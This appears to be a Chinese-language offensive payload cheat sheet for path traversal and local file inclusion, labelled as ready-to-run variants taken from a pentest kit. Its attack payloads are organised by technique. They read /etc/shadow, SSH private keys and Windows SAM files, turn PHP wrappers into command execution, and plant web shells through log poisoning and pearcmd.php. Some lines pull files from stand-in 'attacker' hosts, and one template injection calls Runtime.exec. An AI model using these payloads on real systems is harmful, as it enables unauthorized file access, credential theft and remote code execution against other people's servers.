# payload 原文 · path-traversal-lfi

> 来源：DJ 原包 path-traversal-lfi.md，代码块原样搬入（19 块 / 69 行）。
> 用法：`payload形态库.md` 讲形态分类；本文件给**可直接跑的具体变体**。不要通读，按需 grep。


## 2.1 Linux

```text
../../../etc/passwd
../../../../etc/passwd
../../../../../etc/passwd
....//....//....//etc/passwd       # 过滤 ../ 失败
..%2f..%2f..%2fetc/passwd           # URL 编码
..%252f..%252f..%252fetc/passwd     # 双重 URL 编码
..%c0%af..%c0%afetc/passwd          # Unicode 编码（IIS）
/etc/passwd                         # 绝对路径
/etc/hosts
/etc/shadow                         # 需 root
/proc/self/environ                  # 当前进程环境变量
/proc/self/cmdline                  # 启动命令
/root/.ssh/id_rsa                   # SSH 私钥
/root/.bash_history                 # bash 历史
```


## 2.2 Windows

```text
..\..\..\windows\win.ini
..\..\..\windows\system32\drivers\etc\hosts
..\..\..\windows\repair\sam          # SAM 文件（需 SYSTEM）
..\..\..\windows\repair\system
..\..\..\inetpub\wwwroot\web.config  # IIS 配置
C:\windows\win.ini
\\attacker\share\file.txt            # UNC 路径（外带）
```


## 3.1 php://filter（最常用 — 读源码 + RCE）

```text
php://filter/convert.base64-encode/resource=index.php
php://filter/read=string.rot13/resource=index.php
php://filter/convert.iconv.utf-8.utf-16/resource=index.php
```

```text
php://filter/convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.L6.UCS2|...|resource=php://temp
```

```bash
python3 php_filter_chain_generator.py --command "id"
# 输出超长 filter chain，直接作为 LFI 参数
```


## 3.2 php://input（POST body 作为文件内容）

```text
GET ?file=php://input
POST Body: <?php system('id'); ?>
```


## 3.3 data://（内联数据）

```text
data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==
# base64("<?php system('id'); ?>")
```


## 3.4 phar://（反序列化触发）

```text
phar://uploads/evil.phar
```


## 3.5 zip:// / compress.zlib://（嵌入 webshell）

```bash
# 构造 webshell.zip，内含 shell.php
# 上传后包含：
zip://uploads/webshell.zip#shell.php
```


## 3.6 expect://（命令执行）

```text
expect://id
```


## 4.2 路径 2：日志注入（包含 access log）

```bash
# 1. 注入 PHP 代码到 access log
curl "https://target/" -A "<?php system(\$_GET['c']); ?>"
# 2. 包含日志
?file=/var/log/apache2/access.log&c=id
?file=/var/log/nginx/access.log&c=id
```


## 4.3 路径 3：session 文件包含

```bash
# 1. 注入 PHP 代码到 session
# PHPSESSID 的 session 文件默认在 /tmp/sess_<PHPSESSID>
# 通过控制 session 中的字段注入 PHP 代码（如 User-Agent）
# 2. 包含 session 文件
?file=/tmp/sess_<PHPSESSID>
?file=/var/lib/php/sessions/sess_<PHPSESSID>
```


## 4.4 路径 4：/proc/self/environ（CGI 模式）

```bash
# 1. 注入 PHP 代码到 User-Agent
curl "https://target/?file=/proc/self/environ" -A "<?php system('id'); ?>"
# 2. 包含 /proc/self/environ
```


## 4.5 路径 5：临时文件竞争（PHP < 7.4）

```bash
# 用布鲁斯之斧（Brute Force）找临时文件名
?file=/tmp/phpXXXXXX
# 配合大量并发上传 + 包含请求
```


## 4.6 路径 6：pearcmd.php（PHP 自带 — 高频）

```bash
# pearcmd.php 是 PHP 自带文件，可被 LFI 包含
?file=/usr/local/lib/php/pearcmd.php&+config-create+/<?=phpinfo()?>+/var/www/html/shell.php
# 不同发行版路径不同：
# /usr/share/php/pearcmd.php (Debian)
# /usr/local/lib/php/pearcmd.php (源码编译)
# /usr/lib/php/pearcmd.php (RedHat)
```


## 4.7 路径 7：iconv / gconv（绕过 disable_functions）

```text
?file=php://filter/convert.iconv.UTF-8.UTF-7/resource=/etc/passwd
# 配合 gconv-modules 加载自定义字符集
```


## 5.1 Spring Resource

```text
?file=classpath:../../etc/passwd
?file=file:///etc/passwd
?file=url:http://attacker/evil.xml
```


## 5.2 Tomcat / ServletContext

```text
?file=WEB-INF/web.xml
?file=WEB-INF/classes/application.properties
?file=../webapps/ROOT/WEB-INF/web.xml
```


## 5.3 Velocity / FreeMarker

```text
#set($e="exp")
$e.class.forName("java.lang.Runtime").getMethod("exec",$e.getClass()).invoke($e.class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")
```
